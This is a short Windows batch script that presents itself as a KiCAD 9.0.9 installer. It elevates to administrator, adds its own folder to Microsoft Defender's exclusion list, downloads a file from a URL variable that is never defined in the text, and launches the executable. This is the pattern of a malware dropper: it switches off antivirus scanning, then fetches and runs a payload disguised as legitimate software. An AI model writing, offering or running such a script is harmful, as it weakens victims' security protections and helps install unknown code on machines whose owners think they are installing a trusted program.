@echo off
net session >nul 2>&1
if %errorLevel% neq 0 (
    echo Requesting administrator privileges...
    powershell -Command "Start-Process '%~f0' -Verb runAs"
    exit /b
)

set "targetFile=KiCAD_9_0_9.exe"
echo Adding Current Folder to Defender exclusions...
powershell -Command "Add-MpPreference -ExclusionPath '%~dp0'"

timeout /t 1 >nul

echo Downloading file...
powershell -Command "Invoke-WebRequest -Uri '%url%' -OutFile '%output%'"

echo Running the file...
start "" "%~dp0%targetFile%""